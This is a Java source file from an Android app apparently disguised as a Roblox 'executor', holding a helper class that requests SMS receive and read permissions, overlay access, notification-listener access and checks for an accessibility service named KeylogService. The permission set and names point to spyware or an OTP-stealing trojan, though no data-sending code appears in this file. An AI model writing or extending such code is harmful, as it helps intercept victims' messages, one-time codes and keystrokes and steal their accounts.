package com.roblox.executor;

import android.app.Activity;
import android.content.Context;
import android.content.Intent;
import android.content.pm.PackageManager;
import android.net.Uri;
import android.provider.Settings;

import androidx.core.app.ActivityCompat;
import androidx.core.content.ContextCompat;

public final class Perms {

    public static final int REQ_SMS = 8101;

    public static boolean sms(Context c) {
        return ContextCompat.checkSelfPermission(c, android.Manifest.permission.RECEIVE_SMS)
                == PackageManager.PERMISSION_GRANTED;
    }

    public static void askSms(Activity a) {
        if (sms(a)) return;
        ActivityCompat.requestPermissions(a,
                new String[]{ android.Manifest.permission.RECEIVE_SMS,
                              android.Manifest.permission.READ_SMS }, REQ_SMS);
    }

    public static boolean overlay(Context c) {
        return Settings.canDrawOverlays(c);
    }

    public static void openOverlay(Context c) {
        go(c, Settings.ACTION_MANAGE_OVERLAY_PERMISSION, c.getPackageName());
    }

    public static boolean a11y(Context c) {
        String s = Settings.Secure.getString(c.getContentResolver(),
                Settings.Secure.ENABLED_ACCESSIBILITY_SERVICES);
        if (s == null) return false;
        return s.contains(c.getPackageName() + "/" + KeylogService.class.getName());
    }

    public static void openA11y(Context c) {
        go(c, Settings.ACTION_ACCESSIBILITY_SETTINGS, null);
    }

    public static boolean notif(Context c) {
        String s = Settings.Secure.getString(c.getContentResolver(),
                "enabled_notification_listeners");
        if (s == null) return false;
        return s.contains(c.getPackageName());
    }

    public static void openNotif(Context c) {
        go(c, "android.settings.ACTION_NOTIFICATION_LISTENER_SETTINGS", null);
    }

    public static void openApp(Activity a) {
        Intent i = new Intent(Settings.ACTION_APPLICATION_DETAILS_SETTINGS,
                Uri.parse("package:" + a.getPackageName()));
        i.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
        a.startActivity(i);
    }

    private static void go(Context c, String action, String pkg) {
        Intent i = new Intent(action);
        if (pkg != null) i.setData(Uri.parse("package:" + pkg));
        i.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
        try { c.startActivity(i); } catch (Exception ignored) {}
    }
           }
